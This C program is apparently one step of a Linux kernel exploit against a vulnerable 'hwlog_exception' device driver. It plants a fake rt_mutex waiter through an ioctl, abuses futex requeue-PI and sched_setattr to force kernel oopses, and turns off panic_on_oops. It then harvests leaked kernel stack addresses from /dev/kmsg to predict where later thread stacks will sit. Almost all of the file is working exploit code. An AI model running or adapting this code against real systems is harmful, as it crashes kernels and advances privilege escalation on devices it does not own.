/* Are kernel stacks of consecutively created threads at a fixed stride?
 *
 * Why this matters: the fake rt_mutex must live on our own kernel stack, so we
 * need that stack's absolute address.  /proc/<tid>/stack, /proc/<tid>/syscall
 * and stat's kstkesp are all unavailable, but the OOPS banner prints
 * "task.stack:" -- at the cost of the faulting task's life.  If consecutive
 * stacks sit at a fixed stride, one such leak predicts the stack of any thread
 * created afterwards, and the leaking task's death stops mattering.
 *
 * Each round forks a child that runs the *proven* fault path (fake
 * rt_mutex_waiter with a wild ->lock, then sched_setattr walks into it), waits
 * for it to die, and reads the newest "task.stack:" from /dev/kmsg.
 *
 * NOTE: a wild futex uaddr does NOT work -- get_futex_key() validates the
 * address and returns EFAULT without dereferencing it (measured: zero oopses).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");

    /* exactly one syscall; anything else would overwrite the planted bytes */
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;

    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

/* Run the fault path once in this process and die.  Never returns meaningfully. */
static void fault_once(uint64_t lock_val)
{
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    g_lock_val = lock_val;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;
    *(uint32_t *)((char *)w + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);

    /* Should have faulted.  If not, spin so the parent can still move on. */
    for (;;) pause();
}

static void wr(const char *p, const char *v)
{
    int fd = open(p, O_WRONLY);
    if (fd >= 0) { write(fd, v, strlen(v)); close(fd); }
}

static unsigned long long last_stack(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    unsigned long long found = 0;
    for (int i = 0; i < 300000; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(500); continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack:");
        if (p) {
            unsigned long long v = strtoull(p + 11, NULL, 16);
            if (v) found = v;
        }
    }
    close(fd);
    return found;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "fault")) {
        fault_once(0xdead0000dead0000ull);
        return 0;
    }

    wr("/proc/sys/kernel/panic_on_oops", "0\n");
    printf("[ss] panic_on_oops=0\n");
    fflush(stdout);

    unsigned long long prev = 0;
    for (int round = 0; round < 4; round++) {
        pid_t c = fork();
        if (c == 0) {
            execl("/exploit", "exploit", "fault", (char *)NULL);
            _exit(127);
        }
        /* The faulting task does not exit on its own -- one of its threads is
         * stuck inside the aborted rt_mutex walk, so waitpid() would block
         * forever.  Give it a moment to reach the fault, then kill the group. */
        for (int w = 0; w < 40; w++) {
            int st = 0;
            pid_t r = waitpid(c, &st, WNOHANG);
            if (r == c) break;
            usleep(50000);
        }
        kill(c, SIGKILL);
        {
            int st = 0;
            waitpid(c, &st, 0);
        }
        usleep(150000);
        unsigned long long s = last_stack();
        if (s) {
            if (prev) {
                long long d = (long long)(s - prev);
                printf("[ss] round %d stack=%#llx delta=%#llx (%lld)\n",
                       round, s, (unsigned long long)d, d);
            } else {
                printf("[ss] round %d stack=%#llx\n", round, s);
            }
            prev = s;
        } else {
            printf("[ss] round %d no stack line\n", round);
        }
        fflush(stdout);
    }
    printf("[ss] done\n");
    return 0;
}
